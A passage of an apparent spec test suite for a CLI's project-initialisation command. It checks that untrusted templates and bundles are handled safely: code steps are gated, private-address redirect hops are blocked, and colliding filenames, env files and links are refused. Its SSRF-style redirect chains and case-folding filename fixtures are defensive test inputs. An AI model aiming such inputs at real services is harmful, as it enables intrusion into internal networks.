    'CLI-COMMANDS-INIT-023: a remote template whose config declares a code step is refused without --allow-code, naming the automation and the step, and with --allow-code is created and still says so',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(180_000)
      // GIVEN: a remote template whose automations, in a config/ partial,
      // include a code step
      const { root, target } = await workspace()
      const allowedTarget = join(root, 'allowed-desk')
      const host = await serveBundleHost({
        '/acme/lead-desk/tar.gz/HEAD': {
          body: await codeloadTarball({
            'app.yaml': 'name: lead-desk\nautomations:\n  $ref: ./config/automations.yaml\n',
            'config/automations.yaml': CODE_STEP_AUTOMATIONS_YAML,
          }),
          type: 'application/x-gzip',
        },
      })
      try {
        // WHEN: init is asked for it without --allow-code
        const refused = await initFromTemplateHost(host.origin, ['acme/lead-desk', target])

        // THEN: it exits 1 naming the automation, the step and the flag, and writes nothing
        expect(refused.exitCode).toBe(1)
        expect(printed(refused)).toMatch(/contains code/i)
        expect(printed(refused)).toContain('on-new-lead')
        expect(printed(refused)).toContain('postToSlack')
        expect(printed(refused)).toContain('--allow-code')
        expect(await filesUnder(target)).toEqual([])

        // WHEN: the developer has read it and runs init again with --allow-code
        const allowed = await initFromTemplateHost(host.origin, [
          'acme/lead-desk',
          allowedTarget,
          '--allow-code',
        ])

        // THEN: the project is created, partial included, and the output still
        // names the code step it carries
        expect(allowed.exitCode, printed(allowed)).toBe(0)
        expect(await readFile(join(allowedTarget, 'config', 'automations.yaml'), 'utf8')).toBe(
          CODE_STEP_AUTOMATIONS_YAML
        )
        expect(printed(allowed)).toMatch(/contains code/i)
        expect(printed(allowed)).toContain('postToSlack')
      } finally {
        await host.close()
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-024: --from-url of a document with a code step forks it and says, naming the automation and the step, that the project contains code',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: a host publishing a document with a code step, and one without
      const { root, target } = await workspace()
      const plainTarget = join(root, 'plain-desk')
      const host = await serveBundleHost({
        '/lead-desk.yaml': { body: encode(CODE_STEP_CONFIG_YAML), type: 'application/yaml' },
        '/plain.yaml': { body: encode(PLAIN_CONFIG_YAML), type: 'application/yaml' },
      })
      try {
        // WHEN: init forks the document with the code step
        const forked = await captureCliCommand(
          'init',
          ['--from-url', `${host.origin}/lead-desk.yaml`, target],
          { env: IMPORT_ENV }
        )

        // THEN: the fork is made, verbatim, and the output says the project
        // contains code, naming the automation and the step
        expect(forked.exitCode, printed(forked)).toBe(0)
        expect(await readFile(join(target, 'app.yaml'), 'utf8')).toBe(CODE_STEP_CONFIG_YAML)
        expect(printed(forked)).toMatch(/contains code/i)
        expect(printed(forked)).toContain('on-new-lead')
        expect(printed(forked)).toContain('postToSlack')

        // WHEN: a document with no code is forked
        const plain = await captureCliCommand(
          'init',
          ['--from-url', `${host.origin}/plain.yaml`, plainTarget],
          { env: IMPORT_ENV }
        )

        // THEN: nothing is said about code
        expect(plain.exitCode, printed(plain)).toBe(0)
        expect(printed(plain)).not.toMatch(/contains code/i)
      } finally {
        await host.close()
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-025: --from-url refuses a redirect hop whose host name resolves to a private address, exits 1 naming the hop, writes nothing, and the hop receives no request',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: a published document whose https link redirects to
      // billing-sidecar.test — a name that spells nothing private and resolves
      // to 127.0.0.1, as an internal service's name resolves to its address
      const { root, target } = await workspace()
      const chain = await servePrivateHopChain({
        '/lead-desk.yaml': `https://${PRIVATE_HOP_HOST}/internal/lead-desk.yaml`,
      })
      try {
        // WHEN: the person forks the document with the guard on
        const refused = await captureCliCommand(
          'init',
          ['--from-url', chain.entry('/lead-desk.yaml'), target],
          { env: chain.env(), timeout: 90_000 }
        )

        // THEN: the private hop received no request at all — the counter is
        // the oracle, so a chain that failed for any other reason cannot pass
        expect(
          chain.privateHopConnects(),
          `the redirect hop to ${PRIVATE_HOP_HOST} was followed:\n${printed(refused)}`
        ).toBe(0)

        // AND: the command exits 1 naming the hop as a private-network address,
        // saying every redirect hop is checked and how the operator relaxes it
        expect(refused.exitCode, printed(refused)).toBe(1)
        expect(printed(refused)).toContain(PRIVATE_HOP_HOST)
        expect(printed(refused)).toMatch(/private/i)
        expect(printed(refused)).toMatch(/every redirect hop/i)
        expect(printed(refused)).toContain('SOVRIUM_ALLOW_PRIVATE_OUTBOUND')

        // AND: nothing was written
        await expectNothingWritten(root)

        // AND (control): with the guard relaxed, the very same chain does reach
        // the hop — so the zero above is the guard, not a chain that stopped early
        await captureCliCommand('init', ['--from-url', chain.entry('/lead-desk.yaml'), target], {
          env: chain.env({ relaxed: true }),
          timeout: 90_000,
        })
        expect(chain.privateHopConnects()).toBeGreaterThan(0)
      } finally {
        await chain.close()
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-026: --from-bundle refuses a redirect hop whose host name resolves to a private address, exits 1 naming the hop, writes nothing, and the hop receives no request',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: a partner's short link that redirects to a bucket URL on
      // billing-sidecar.test, a name resolving to 127.0.0.1
      const { root, target } = await workspace()
      const chain = await servePrivateHopChain({
        '/s/crm-fr': `https://${PRIVATE_HOP_HOST}/bucket/starters/atelier-crm-fr.tar.gz`,
      })
      try {
        // WHEN: the person opens the short link with the guard on
        const refused = await importBundle([chain.entry('/s/crm-fr'), target], {
          env: chain.env(),
        })

        // THEN: the private hop received no request at all
        expect(
          chain.privateHopConnects(),
          `the redirect hop to ${PRIVATE_HOP_HOST} was followed:\n${printed(refused)}`
        ).toBe(0)

        // AND: the command exits 1 naming the hop as a private-network address,
        // saying every redirect hop is checked and how the operator relaxes it
        expect(refused.exitCode, printed(refused)).toBe(1)
        expect(printed(refused)).toContain(PRIVATE_HOP_HOST)
        expect(printed(refused)).toMatch(/private/i)
        expect(printed(refused)).toMatch(/every redirect hop/i)
        expect(printed(refused)).toContain('SOVRIUM_ALLOW_PRIVATE_OUTBOUND')

        // AND: nothing was written
        await expectNothingWritten(root)

        // AND (control): relaxed, the same chain reaches the hop
        await importBundle([chain.entry('/s/crm-fr'), target], {
          env: chain.env({ relaxed: true }),
        })
        expect(chain.privateHopConnects()).toBeGreaterThan(0)
      } finally {
        await chain.close()
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-027: --from-url --inspect prints the inspection JSON the bundle road prints, listing each code step under containsCode, and writes nothing',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: a host publishing a lead desk with a code step, a plain desk,
      // and a document that leans on another host through a remote $ref
      const { root, archives } = await workspace()
      const codeBytes = encode(CODE_STEP_CONFIG_YAML)
      const plainBytes = encode(PLAIN_CONFIG_YAML)
      const host = await serveBundleHost({
        '/lead-desk.yaml': { body: codeBytes, type: 'application/yaml' },
        '/plain.yaml': { body: plainBytes, type: 'application/yaml' },
        '/remote-ref.yaml': {
          body: encode(
            'name: lead-desk\nautomations:\n  $ref: https://cdn.partner.example/automations.yaml\n'
          ),
          type: 'application/yaml',
        },
      })
      const inspectUrl = (url: string) =>
        captureCliCommand('init', ['--from-url', url, '--inspect', '--json'], {
          cwd: archives,
          env: IMPORT_ENV,
        })
      try {
        // WHEN: the desktop shell inspects the document before its consent screen
        const inspected = await inspectUrl(`${host.origin}/lead-desk.yaml`)

        // THEN: one JSON object, in the bundle road's shape, describes the exact
        // bytes fetched and names the code step the project would carry
        expect(inspected.exitCode, printed(inspected)).toBe(0)
        expect(JSON.parse(inspected.stdout)).toEqual({
          host: new URL(host.origin).host,
          name: 'lead-desk',
          size: codeBytes.byteLength,
          sha256: sha256Hex(codeBytes),
          verdict: 'unverified',
          containsDemoData: false,
          containsCode: [{ automation: 'on-new-lead', step: 'postToSlack' }],
          file: null,
        })
        // AND: no project and no download were written
        expect(await readdir(root)).toEqual(['archives'])
        expect(await readdir(archives)).toEqual([])

        // WHEN: a document with no code is inspected
        const plain = await inspectUrl(`${host.origin}/plain.yaml`)

        // THEN: it reports an empty containsCode, and still writes nothing
        expect(plain.exitCode, printed(plain)).toBe(0)
        expect(JSON.parse(plain.stdout)).toMatchObject({
          name: 'lead-desk-plain',
          sha256: sha256Hex(plainBytes),
          containsCode: [],
          file: null,
        })
        expect(await readdir(archives)).toEqual([])

        // WHEN: a TypeScript config, a plain-http address on a public host, and a
        // document carrying a remote $ref are inspected
        const typescript = await inspectUrl(`${host.origin}/lead-desk.ts`)
        const plainHttp = await inspectUrl('http://starters.partner.example/lead-desk.yaml')
        const remoteRef = await inspectUrl(`${host.origin}/remote-ref.yaml`)

        // THEN: each is refused with exit 1 and its reason, and nothing is written
        expect(typescript.exitCode, printed(typescript)).toBe(1)
        expect(printed(typescript)).toContain('.ts config')
        expect(plainHttp.exitCode, printed(plainHttp)).toBe(1)
        expect(printed(plainHttp)).toContain('https://')
        expect(remoteRef.exitCode, printed(remoteRef)).toBe(1)
        expect(printed(remoteRef)).toContain('remote $ref')
        expect(await readdir(root)).toEqual(['archives'])
        expect(await readdir(archives)).toEqual([])
      } finally {
        await host.close()
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-029: a bare init and init --typescript each write a PRODUCT.md opening with the business-brief marker, and no DESIGN.md nor anything under .impeccable/',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: an empty workspace, and the two configs a bare init can write:
      // the default app.yaml, and the app.ts that --typescript writes
      const root = await mkdtemp(join(tmpdir(), 'sovrium-init-records-'))
      const scaffolds = [
        { name: 'atelier-notes', flags: [], config: 'app.yaml' },
        { name: 'atelier-typed', flags: ['--typescript'], config: 'app.ts' },
      ] as const

      try {
        for (const scaffold of scaffolds) {
          const target = join(root, scaffold.name)

          // WHEN: init scaffolds the project under that name
          const result = await captureCliCommand('init', [
            target,
            '--name',
            scaffold.name,
            ...scaffold.flags,
          ])
          expect(result.exitCode, printed(result)).toBe(0)

          // THEN: PRODUCT.md is the business brief: it opens with the neutral
          // marker, not a design agent's schema comment, says the platform is
          // the web and the app a Sovrium configuration, and marks its users as
          // not recorded rather than inventing them
          const product = await readFile(join(target, 'PRODUCT.md'), 'utf8')
          expect(product.split('\n').slice(0, 3)).toEqual(['# Product', '', PRODUCT_BRIEF_MARKER])
          expect(product).not.toContain(PRODUCT_SCHEMA_COMMENT)
          expect(sectionBody(product, 'Platform')).toBe('web')
          expect(sectionBody(product, 'Stack')).toContain(
            `Sovrium configuration (${scaffold.config}`
          )
          expect(sectionBody(product, 'Users')).toMatch(/^Not recorded yet\./)
          expect(sectionBody(product, 'Brand Commitments')).toContain(scaffold.name)

          // AND: no design agent's records: no DESIGN.md, nothing under .impeccable/
          expect(existsSync(join(target, 'DESIGN.md')), scaffold.name).toBe(false)
          expect(existsSync(join(target, '.impeccable')), scaffold.name).toBe(false)
        }
      } finally {
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-030: init --force rewrites the config but leaves a hand-written PRODUCT.md and DESIGN.md as they were, writing nothing under .impeccable/, and a project with only its own PRODUCT.md gets no DESIGN.md',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: a project whose owner wrote both records by hand, and a second
      // one holding only its own PRODUCT.md, each with a config from last week
      const root = await mkdtemp(join(tmpdir(), 'sovrium-init-records-'))
      const both = join(root, 'atelier-notes')
      const productOnly = join(root, 'atelier-ledger')
      const handProduct =
        '# Product\n\n<!-- impeccable:product-schema 1 -->\n\n## Users\n\nThe two partners of Atelier Notes and their bookkeeper.\n'
      const handDesign =
        '# Atelier Notes design\n\nWarm paper tones, one serif for headings, nothing that blinks.\n'
      await mkdir(both, { recursive: true })
      await mkdir(productOnly, { recursive: true })
      await writeFile(join(both, 'app.yaml'), 'name: atelier-notes-old\n')
      await writeFile(join(both, 'PRODUCT.md'), handProduct)
      await writeFile(join(both, 'DESIGN.md'), handDesign)
      await writeFile(join(productOnly, 'app.yaml'), 'name: atelier-ledger-old\n')
      await writeFile(join(productOnly, 'PRODUCT.md'), handProduct)

      try {
        // WHEN: init runs over both with --force and a new name
        const forced = await captureCliCommand('init', [both, '--force', '--name', 'atelier-notes'])
        const forcedProductOnly = await captureCliCommand('init', [
          productOnly,
          '--force',
          '--name',
          'atelier-ledger',
        ])

        // THEN: both succeed, and --force did what it is for: the config is new
        expect(forced.exitCode, printed(forced)).toBe(0)
        expect(forcedProductOnly.exitCode, printed(forcedProductOnly)).toBe(0)
        expect(await readFile(join(both, 'app.yaml'), 'utf8')).toContain('atelier-notes')
        expect(await readFile(join(both, 'app.yaml'), 'utf8')).not.toContain('atelier-notes-old')

        // AND: the hand-written records are byte-for-byte what their owner wrote
        expect(await readFile(join(both, 'PRODUCT.md'), 'utf8')).toBe(handProduct)
        expect(await readFile(join(both, 'DESIGN.md'), 'utf8')).toBe(handDesign)
        expect(existsSync(join(both, '.impeccable'))).toBe(false)

        // AND: the project holding only its PRODUCT.md keeps it and is given no
        // DESIGN.md: init writes no design agent's records
        expect(await readFile(join(productOnly, 'PRODUCT.md'), 'utf8')).toBe(handProduct)
        expect(existsSync(join(productOnly, 'DESIGN.md'))).toBe(false)
        expect(existsSync(join(productOnly, '.impeccable'))).toBe(false)
      } finally {
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-031: a remote app.ts template created with --allow-code and a --from-url fork get PRODUCT.md and no DESIGN.md, the app.ts is never run, and the output names no DESIGN.md command',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(180_000)
      // GIVEN: a remote template whose config is an app.ts program that leaves a
      // file behind the moment anything runs it, and a published YAML document
      const { root, target } = await workspace()
      const forkTarget = join(root, 'plain-desk')
      const ranMarker = join(root, 'app-ts-was-run')
      const appTs = [
        "import { writeFileSync } from 'node:fs'",
        `writeFileSync(${JSON.stringify(ranMarker)}, 'evaluated')`,
        "export default { name: 'lead-desk' }",
        '',
      ].join('\n')
      const host = await serveBundleHost({
        '/acme/lead-desk/tar.gz/HEAD': {
          body: await codeloadTarball({ 'app.ts': appTs }),
          type: 'application/x-gzip',
        },
        '/plain.yaml': { body: encode(PLAIN_CONFIG_YAML), type: 'application/yaml' },
      })

      try {
        // WHEN: the developer, having read it, creates the template with --allow-code
        const created = await initFromTemplateHost(host.origin, [
          'acme/lead-desk',
          target,
          '--allow-code',
        ])

        // THEN: the project gets its business brief, and no design records
        expect(created.exitCode, printed(created)).toBe(0)
        const product = await readFile(join(target, 'PRODUCT.md'), 'utf8')
        expect(product.split('\n')[2]).toBe(PRODUCT_BRIEF_MARKER)
        expect(sectionBody(product, 'Stack')).toContain('Sovrium configuration (app.ts')
        expect(existsSync(join(target, 'DESIGN.md'))).toBe(false)
        expect(existsSync(join(target, '.impeccable'))).toBe(false)

        // AND: the app.ts was copied, never run
        expect(await readFile(join(target, 'app.ts'), 'utf8')).toBe(appTs)
        expect(existsSync(ranMarker)).toBe(false)

        // AND: the output does not propose writing DESIGN.md: that record is the
        // design agent's, which comes with `sovrium add impeccable`
        expect(printed(created)).not.toContain(DESIGN_MD_COMMAND)

        // WHEN: a published document is forked
        const forked = await captureCliCommand(
          'init',
          ['--from-url', `${host.origin}/plain.yaml`, forkTarget],
          { env: IMPORT_ENV }
        )

        // THEN: the fork gets the same: a PRODUCT.md naming the app the document
        // names, no DESIGN.md, and no command to write one
        expect(forked.exitCode, printed(forked)).toBe(0)
        const forkedProduct = await readFile(join(forkTarget, 'PRODUCT.md'), 'utf8')
        expect(forkedProduct.split('\n')[2]).toBe(PRODUCT_BRIEF_MARKER)
        expect(sectionBody(forkedProduct, 'Brand Commitments')).toContain('lead-desk-plain')
        expect(existsSync(join(forkTarget, 'DESIGN.md'))).toBe(false)
        expect(existsSync(join(forkTarget, '.impeccable'))).toBe(false)
        expect(printed(forked)).not.toContain(DESIGN_MD_COMMAND)
      } finally {
        await host.close()
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-032: two entries one name on a disk that folds case and Unicode form (a long s and s, the Kelvin sign and k, a composed and a decomposed accent) are refused by path, and nothing is written',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(180_000)
      // GIVEN: one starter per pair of public files a macOS disk opens as one
      // file, though lower-casing alone tells them apart
      const { root, target, archives } = await workspace()
      const listed = starterEntries()
      const pairs: ReadonlyArray<{
        readonly name: string
        readonly first: string
        readonly second: string
      }> = [
        // `ſ` is the long s, which lower-cases to itself and upper-cases to S
        { name: 'long-s', first: 'public/sitemap.xml', second: 'public/ſitemap.xml' },
        // `K` is the Kelvin sign, which lower-cases to k
        { name: 'kelvin', first: 'public/kiosk.svg', second: 'public/Kiosk.svg' },
        // the same `café`, its é composed (U+00E9) then decomposed (e + U+0301)
        { name: 'accent', first: 'public/menu-café.svg', second: 'public/menu-café.svg' },
      ]
      try {
        for (const { name, first, second } of pairs) {
          const archive = await writeArchive(
            archives,
            `${name}.tar.gz`,
            packBundle({
              listed: [
                ...listed,
                { path: first, bytes: titledSvg(`${name} (first)`) },
                { path: second, bytes: titledSvg(`${name} (second)`) },
              ],
            })
          )
          // WHEN: the person opens it
          const imported = await importBundle([archive, target])
          // THEN: it is refused, naming both entries
          expect(imported.exitCode, name).not.toBe(0)
          expect(printed(imported).normalize('NFC'), name).toContain(first.normalize('NFC'))
          expect(printed(imported), name).toContain(second)
          // AND: nothing is written
          await expectNothingWritten(root)
        }

        // AND (CONTROL): two public files whose names differ by more than
        // case or accent encoding import side by side
        const distinct = await writeArchive(
          archives,
          'distinct.tar.gz',
          packBundle({
            listed: [
              ...listed,
              { path: 'public/kiosk.svg', bytes: titledSvg('kiosk') },
              { path: 'public/kiosque.svg', bytes: titledSvg('kiosque') },
            ],
          })
        )
        const opened = await importBundle([distinct, target])
        expect(opened.exitCode, printed(opened)).toBe(0)
        expect(existsSync(join(target, 'public', 'kiosk.svg'))).toBe(true)
        expect(existsSync(join(target, 'public', 'kiosque.svg'))).toBe(true)
      } finally {
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-033: a bare init, init --typescript and init --template hello-world each write AGENTS.md, a CLAUDE.md that imports it, the same skills in both folders and a .mcp.json running sovrium mcp',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(180_000)
      // GIVEN: an empty workspace and three ways a person starts a project
      const root = await mkdtemp(join(tmpdir(), 'sovrium-init-portable-'))
      const scaffolds = [
        { name: 'harbour-log', flags: [] },
        { name: 'harbour-typed', flags: ['--typescript'] },
        { name: 'harbour-hello', flags: ['--template', 'hello-world'] },
      ] as const

      try {
        for (const scaffold of scaffolds) {
          const target = join(root, scaffold.name)

          // WHEN: init scaffolds it
          const result = await captureCliCommand('init', [
            target,
            '--name',
            scaffold.name,
            ...scaffold.flags,
          ])
          expect(result.exitCode, printed(result)).toBe(0)

          // THEN: AGENTS.md is the brief every client reads: it names the app,
          // how to run it, the business brief, the core skill and the manual
          const brief = await readFile(join(target, 'AGENTS.md'), 'utf8')
          expect(brief, scaffold.name).toContain(scaffold.name)
          expect(brief, scaffold.name).toContain('sovrium dev')
          expect(brief, scaffold.name).toContain('PRODUCT.md')
          expect(brief, scaffold.name).toContain('sovrium-app')
          expect(brief, scaffold.name).toContain('sovrium docs')

          // AND: CLAUDE.md is only a pointer: its first line imports AGENTS.md
          const claudeMd = await readFile(join(target, 'CLAUDE.md'), 'utf8')
          expect(claudeMd.split('\n')[0], scaffold.name).toBe('@AGENTS.md')
          expect(Buffer.byteLength(claudeMd, 'utf8'), scaffold.name).toBeLessThan(200)

          // AND: the same skills, file for file and byte for byte, in the folder
          // Codex, Copilot, Gemini CLI and OpenCode read and in Claude Code's
          const agentsSkills = join(target, '.agents', 'skills')
          const claudeSkills = join(target, '.claude', 'skills')
          const agentsFiles = await skillFilesUnder(agentsSkills)
          expect(agentsFiles, scaffold.name).toContain(join('sovrium-app', 'SKILL.md'))
          expect(await skillFilesUnder(claudeSkills), scaffold.name).toEqual(agentsFiles)
          for (const file of agentsFiles) {
            expect(await readFile(join(claudeSkills, file), 'utf8'), file).toBe(
              await readFile(join(agentsSkills, file), 'utf8')
            )
          }

          // AND: .mcp.json connects the project to sovrium mcp, by a path that
          // survives a clone or a move
          const mcp = JSON.parse(await readFile(join(target, '.mcp.json'), 'utf8')) as {
            readonly mcpServers?: Readonly<Record<string, unknown>>
          }
          expect(mcp.mcpServers, scaffold.name).toEqual({
            sovrium: { command: 'sovrium', args: ['mcp', '--project', '.'] },
          })
        }
      } finally {
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-034: the AGENTS.md of a bare init and of init --typescript is at most 2048 bytes and still names sovrium dev, PRODUCT.md, the sovrium-app skill and MCP_CONFIG_WRITE',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: an empty workspace, and a weak local model that can afford 2 KB
      // of brief on every turn
      const root = await mkdtemp(join(tmpdir(), 'sovrium-init-brief-'))
      const scaffolds = [
        { name: 'tide-tables', flags: [] },
        { name: 'tide-typed', flags: ['--typescript'] },
      ] as const

      try {
        for (const scaffold of scaffolds) {
          const target = join(root, scaffold.name)

          // WHEN: init scaffolds the project
          const result = await captureCliCommand('init', [
            target,
            '--name',
            scaffold.name,
            ...scaffold.flags,
          ])
          expect(result.exitCode, printed(result)).toBe(0)

          // THEN: the brief fits the budget, counted in UTF-8 bytes
          const brief = await readFile(join(target, 'AGENTS.md'), 'utf8')
          expect(Buffer.byteLength(brief, 'utf8'), scaffold.name).toBeLessThanOrEqual(
            BRIEF_BUDGET_BYTES
          )

          // AND: it still carries what every turn needs, so the diet cannot be
          // won by emptying it
          expect(brief, scaffold.name).toContain('sovrium dev')
          expect(brief, scaffold.name).toContain('PRODUCT.md')
          expect(brief, scaffold.name).toContain('sovrium-app')
          expect(brief, scaffold.name).toContain('MCP_CONFIG_WRITE')
        }
      } finally {
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-035: init --force keeps an existing AGENTS.md, a CLAUDE.md that does not import it and a .mcp.json with another server byte for byte, and says what to add to each',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: a project its owner already set up for their own AI client
      const root = await mkdtemp(join(tmpdir(), 'sovrium-init-portable-keep-'))
      const target = join(root, 'quay-rota')
      const ownBrief =
        '# Quay rota\n\nShift planning for the harbour office. Ask before renaming a table.\n'
      const ownClaudeMd = '# Quay rota\n\nKeep answers short; the team reads them on a phone.\n'
      const ownMcpJson = `${JSON.stringify(
        { mcpServers: { notes: { command: 'notes-mcp', args: ['--readonly'] } } },
        null,
        2
      )}\n`
      await mkdir(target, { recursive: true })
      await writeFile(join(target, 'app.yaml'), 'name: quay-rota-old\n')
      await writeFile(join(target, 'AGENTS.md'), ownBrief)
      await writeFile(join(target, 'CLAUDE.md'), ownClaudeMd)
      await writeFile(join(target, '.mcp.json'), ownMcpJson)

      try {
        // WHEN: init runs over it with --force, which governs the config only
        const result = await captureCliCommand('init', [target, '--force', '--name', 'quay-rota'])

        // THEN: it succeeds and the config is new
        expect(result.exitCode, printed(result)).toBe(0)
        expect(await readFile(join(target, 'app.yaml'), 'utf8')).not.toContain('quay-rota-old')

        // AND: the three files the owner wrote are byte for byte as they were
        expect(await readFile(join(target, 'AGENTS.md'), 'utf8')).toBe(ownBrief)
        expect(await readFile(join(target, 'CLAUDE.md'), 'utf8')).toBe(ownClaudeMd)
        expect(await readFile(join(target, '.mcp.json'), 'utf8')).toBe(ownMcpJson)

        // AND: the output says what to add by hand: the import line, and the
        // sovrium server with the command it runs
        const output = printed(result)
        expect(output).toContain('@AGENTS.md')
        expect(output).toContain('CLAUDE.md')
        expect(output).toContain('.mcp.json')
        expect(output).toContain('sovrium mcp --project .')
      } finally {
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-036: init installs no optional resource, its .mcp.json holds only sovrium, and the output and AGENTS.md each name sovrium add --list',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: an empty workspace
      const root = await mkdtemp(join(tmpdir(), 'sovrium-init-optional-'))
      const target = join(root, 'pier-bookings')

      try {
        // WHEN: a project is scaffolded
        const result = await captureCliCommand('init', [target, '--name', 'pier-bookings'])
        expect(result.exitCode, printed(result)).toBe(0)

        // THEN: every skill folder in either place is one of Sovrium's own: no
        // design critic, copy editor or other optional skill was installed
        for (const folder of [join('.agents', 'skills'), join('.claude', 'skills')]) {
          const skills = (await readdir(join(target, folder), { withFileTypes: true }))
            .filter((entry) => entry.isDirectory())
            .map((entry) => entry.name)
          expect(skills.length, folder).toBeGreaterThan(0)
          expect(
            skills.filter((name) => !name.startsWith('sovrium-')),
            folder
          ).toEqual([])
        }

        // AND: no optional MCP server either
        const mcp = JSON.parse(await readFile(join(target, '.mcp.json'), 'utf8')) as {
          readonly mcpServers?: Readonly<Record<string, unknown>>
        }
        expect(Object.keys(mcp.mcpServers ?? {})).toEqual(['sovrium'])

        // AND: the optional tools are proposed, once, where a person and an AI look
        expect(printed(result)).toContain('sovrium add --list')
        expect(await readFile(join(target, 'AGENTS.md'), 'utf8')).toContain('sovrium add --list')
      } finally {
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-037: init --from-bundle restores the AGENTS.md, CLAUDE.md and PRODUCT.md a bundle carries at the project root, byte for byte, in place of the ones init would write',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: the Atelier CRM starter in the portable layout, bundled by
      // `sovrium bundle`: its own brief, a CLAUDE.md that imports it, its
      // business brief and its first prompt
      const { root, target, archives } = await workspace()
      const source = join(archives, 'source')
      const notes: Readonly<Record<string, string>> = {
        'AGENTS.md':
          '# Atelier CRM\n\nA starter CRM for a furniture workshop. Read PRODUCT.md first.\n',
        'CLAUDE.md': '@AGENTS.md\n\nThis project keeps its instructions in AGENTS.md.\n',
        'PRODUCT.md':
          '# Atelier CRM\n\nWho it serves: a six-person furniture workshop quoting custom tables.\n',
        'PROMPT.md': STARTER_PROMPT_MD,
      }
      try {
        await mkdir(source, { recursive: true })
        await writeFile(
          join(source, 'app.yaml'),
          [
            'name: atelier-crm',
            'tables:',
            '  - id: 1',
            '    name: contacts',
            '    fields:',
            '      - { id: 1, name: name, type: single-line-text, required: true }',
            '',
          ].join('\n')
        )
        for (const [path, text] of Object.entries(notes)) await writeFile(join(source, path), text)
        const archive = join(archives, 'atelier-crm.tar.gz')
        const bundle = await captureCliCommand('bundle', [
          join(source, 'app.yaml'),
          '--output',
          archive,
        ])
        expect(bundle.exitCode, printed(bundle)).toBe(0)

        // WHEN: the person opens that archive as a new project
        const imported = await importBundle([archive, target])
        expect(imported.exitCode, printed(imported)).toBe(0)

        // THEN: each note is the starter's own, at the root, byte for byte —
        // never replaced by the brief init writes for a project of its own
        for (const [path, text] of Object.entries(notes)) {
          expect(await readFile(join(target, path), 'utf8'), path).toBe(text)
        }
        expect(existsSync(join(target, 'project'))).toBe(false)

        // AND: the project validates
        const validation = await captureCliCommand('validate', [join(target, 'app.yaml')])
        expect(validation.exitCode, printed(validation)).toBe(0)
      } finally {
        await rm(root, { recursive: true, force: true })
      }
    }
  )

  test(
    'CLI-COMMANDS-INIT-038: a remote template’s environment files are left out and named, in any folder and letter case, while its .env.example and every other file are created, and a .env already in the folder is kept',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(180_000)
      // GIVEN: a remote template that carries environment files and an example
      // WHEN: a person creates a project from it
      // THEN: the project holds the example and no environment file, each one named
      await expectRemoteTemplateLeavesEnvironmentFilesOut()
    }
  )

  test(
    'CLI-COMMANDS-INIT-039: init --from-bundle leaves out and names the environment files a bundle carries, whoever signed it, and writes its .env.example and every other file',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: a signed bundle that carries environment files and an example
      // WHEN: a person opens it as a new project
      // THEN: the project holds the example and no environment file, each one named
      await expectBundleLeavesEnvironmentFilesOut()
    }
  )

  test(
    'CLI-COMMANDS-INIT-040: a data directory in a remote template or a bundle is never written, in any folder and letter case, and is named as left out, while a data directory already in the folder is kept',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(180_000)
      // GIVEN: a remote template and a bundle that carry data directories
      // WHEN: a person creates a project from each
      // THEN: none is written, each one is named, and their own stays as it was
      await expectDataDirectoriesLeftOut()
    }
  )

  test(
    'CLI-COMMANDS-INIT-041: a remote template’s links are left out and named, a link to a folder included, and every regular file is created',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: a remote template that carries a link to a file and one to a folder
      // WHEN: a person creates a project from it
      // THEN: every regular file is there, and both links are named, not copied
      await expectTemplateLinksLeftOut()
    }
  )

  test(
    'CLI-COMMANDS-INIT-042: when a remote template cannot be written to its end, init exits 1 naming the file that stopped it and the folder that now holds a part of it, and never says that nothing changed',
    { tag: ['@spec', '@domain:cli'] },
    async () => {
      test.setTimeout(120_000)
      // GIVEN: a file of the person where the remote template has a folder
      // WHEN: they create the project there
      // THEN: it exits 1 naming the file that stopped it and the folder
      await expectPartialTemplateNamed()
    }
  )

  test(
